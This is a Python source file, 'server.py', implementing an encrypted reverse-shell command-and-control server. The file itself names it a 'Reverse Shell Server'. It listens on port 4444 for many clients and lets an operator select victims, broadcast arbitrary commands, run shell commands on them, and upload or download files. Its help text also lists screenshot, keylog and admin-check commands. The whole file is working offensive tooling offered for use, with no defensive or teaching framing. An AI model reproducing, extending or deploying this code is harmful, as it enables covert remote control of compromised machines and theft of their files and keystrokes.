# Provided server.py 
import socket
import ssl
import threading
import subprocess
from pathlib import Path
import uuid
import time
from typing import Dict, Optional, Tuple

class ClientConnection:
    def __init__(self, conn: ssl.SSLSocket, addr: Tuple[str, int]):
        self.conn = conn
        self.addr = addr
        self.id = str(uuid.uuid4())[:8]
        self.last_active = time.time()
        self.active = True

class EncryptedServer:
    def __init__(self):
        self.host = "0.0.0.0"
        self.port = 4444
        self.context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        self.generate_certificate()
        self.context.load_cert_chain("server.crt", "server.key")
        self.context.set_ciphers('ECDHE-RSA-AES256-GCM-SHA384:ECDHE-RSA-AES128-GCM-SHA256')
        self.clients: Dict[str, ClientConnection] = {}
        self.clients_lock = threading.Lock()
        self.current_client: Optional[ClientConnection] = None
        self.command_history = []
        self.running = True

    def generate_certificate(self):
        if not Path("server.key").is_file() or not Path("server.crt").is_file():
            print("Generating self-signed certificate...")
            subprocess.run([
                'openssl', 'genrsa', '-out', 'server.key', '2048'
            ], check=True)
            subprocess.run([
                'openssl', 'req', '-new', '-x509',
                '-key', 'server.key',
                '-out', 'server.crt',
                '-days', '365',
                '-subj', '/CN=localhost'
            ], check=True)
            print("Certificate generated successfully")

    def broadcast_command(self, command: str):
        with self.clients_lock:
            for client_id, client in list(self.clients.items()):
                if client.active:
                    try:
                        client.conn.sendall((command + '\n').encode())
                        client.last_active = time.time()
                        print(f"[BROADCAST] Sent to {client_id} ({client.addr[0]}:{client.addr[1]})")
                    except (ssl.SSLError, ConnectionResetError, BrokenPipeError) as e:
                        print(f"[ERROR] Failed to send to {client_id}: {e}")
                        client.active = False
                        self.clients.pop(client_id, None)

    def send_to_client(self, client: ClientConnection, command: str) -> Optional[str]:
        try:
            client.conn.sendall((command + '\n').encode())
            client.last_active = time.time()
            
            if command.lower() in ['exit', 'download']:
                return None
                
            output = b''
            while True:
                try:
                    chunk = client.conn.recv(4096)
                    if not chunk:
                        break
                    output += chunk
                    if b"END_OF_OUTPUT" in output:
                        output = output.replace(b"END_OF_OUTPUT", b"")
                        break
                except (ssl.SSLWantReadError, ConnectionResetError, BrokenPipeError):
                    break
            
            return output.decode('utf-8', errors='ignore')
        except (ssl.SSLError, ConnectionResetError, BrokenPipeError) as e:
            print(f"[ERROR] Connection lost to {client.id}: {e}")
            client.active = False
            with self.clients_lock:
                self.clients.pop(client.id, None)
            return None

    def handle_client(self, client: ClientConnection):
        try:
            print(f"\n[NEW CONNECTION] {client.id} from {client.addr[0]}:{client.addr[1]}")
            while client.active and self.running:
                time.sleep(1)  # Keep connection alive
                client.last_active = time.time()
        finally:
            client.conn.close()
            with self.clients_lock:
                if client.id in self.clients:
                    print(f"\n[INFO] Connection closed: {client.id} ({client.addr[0]}:{client.addr[1]})")
                    client.active = False
                    self.clients.pop(client.id, None)
                    if self.current_client == client:
                        self.current_client = None

    def list_clients(self):
        with self.clients_lock:
            print("\n=== Active Connections ===")
            if not self.clients:
                print("No active connections")
            for client_id, client in self.clients.items():
                if client.active:
                    print(f"ID: {client_id}, Address: {client.addr[0]}:{client.addr[1]}, "
                          f"Last Active: {time.ctime(client.last_active)}")

    def download_file(self, filename: str, client: ClientConnection):
        try:
            with open(filename, 'wb') as f:
                self.send_to_client(client, f"download {filename}")
                while True:
                    data = client.conn.recv(4096)
                    if not data or b"END_OF_FILE" in data:
                        break
                    f.write(data)
            print(f"[SUCCESS] File {filename} downloaded from {client.id}")
        except Exception as e:
            print(f"[ERROR] Failed to download file: {e}")

    def command_loop(self):
        print("\n=== Reverse Shell Server ===")
        print("Commands: list, select <id>, broadcast <cmd>, history, exit")
        print("Client-specific commands: upload <file>, download <file>, screenshot, keylog, is_admin, history")
        
        while self.running:
            try:
                cmd = input("\nserver> ").strip()
                if not cmd:
                    continue
                
                self.command_history.append(cmd)
                if len(self.command_history) > 100:
                    self.command_history.pop(0)

                if cmd.lower() == "exit":
                    self.running = False
                    with self.clients_lock:
                        for client in list(self.clients.values()):
                            self.send_to_client(client, "exit")
                            client.conn.close()
                            client.active = False
                        self.clients.clear()
                    break

                elif cmd.lower() == "list":
                    self.list_clients()

                elif cmd.lower().startswith("select "):
                    client_id = cmd[7:].strip()
                    with self.clients_lock:
                        if client_id in self.clients and self.clients[client_id].active:
                            self.current_client = self.clients[client_id]
                            print(f"[INFO] Switched to client {client_id} ({self.current_client.addr[0]}:{self.current_client.addr[1]})")
                        else:
                            print(f"[ERROR] Invalid or disconnected client ID: {client_id}")

                elif cmd.lower().startswith("broadcast "):
                    command = cmd[10:].strip()
                    self.broadcast_command(command)

                elif cmd.lower() == "history":
                    print("\n=== Command History ===")
                    for i, hist_cmd in enumerate(self.command_history, 1):
                        print(f"{i}: {hist_cmd}")

                elif self.current_client:
                    if cmd.lower().startswith("download "):
                        filename = cmd[9:].strip()
                        self.download_file(filename, self.current_client)
                    elif cmd.lower().startswith("upload "):
                        filename = cmd[7:].strip()
                        if Path(filename).is_file():
                            output = self.send_to_client(self.current_client, f"upload {filename}")
                            if output:
                                print(f"\n[CLIENT OUTPUT]\n{output}\n")
                            with open(filename, 'rb') as f:
                                while chunk := f.read(4096):
                                    self.current_client.conn.sendall(chunk)
                            self.current_client.conn.sendall(b"\nEND_OF_FILE")
                            print(f"[SUCCESS] File {filename} uploaded to {self.current_client.id}")
                        else:
                            print(f"[ERROR] File {filename} not found")
                    else:
                        output = self.send_to_client(self.current_client, cmd)
                        if output:
                            print(f"\n[CLIENT OUTPUT]\n{output}\n")
                else:
                    print("[ERROR] No client selected. Use 'select <id>' first")
                    
            except KeyboardInterrupt:
                print("\n[INFO] Server shutdown requested")
                self.running = False
                break
            except Exception as e:
                print(f"[ERROR] Command error: {e}")

    def start(self):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind((self.host, self.port))
            sock.listen(10)
            print(f"Server listening on {self.host}:{self.port} (TLS enabled)")
            print("Waiting for client connections...")
            
            # Start command loop in a separate thread
            command_thread = threading.Thread(target=self.command_loop, daemon=True)
            command_thread.start()

            while self.running:
                try:
                    client_sock, addr = sock.accept()
                    ssl_conn = self.context.wrap_socket(
                        client_sock,
                        server_side=True,
                        do_handshake_on_connect=True,
                        suppress_ragged_eofs=True
                    )
                    client = ClientConnection(ssl_conn, addr)
                    with self.clients_lock:
                        self.clients[client.id] = client
                    # Start client handler thread
                    client_thread = threading.Thread(
                        target=self.handle_client,
                        args=(client,),
                        daemon=True
                    )
                    client_thread.start()
                except Exception as e:
                    if self.running:
                        print(f"[SERVER ERROR] {e}")

if __name__ == "__main__":
    try:
        subprocess.run(['openssl', 'version'], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    except Exception:
        print("Error: OpenSSL not found. Install from:")
        print("Windows: https://slproweb.com/products/Win32OpenSSL.html")
        print("Linux/macOS: Use package manager")
        exit(1)
    
    server = EncryptedServer()
    server.start()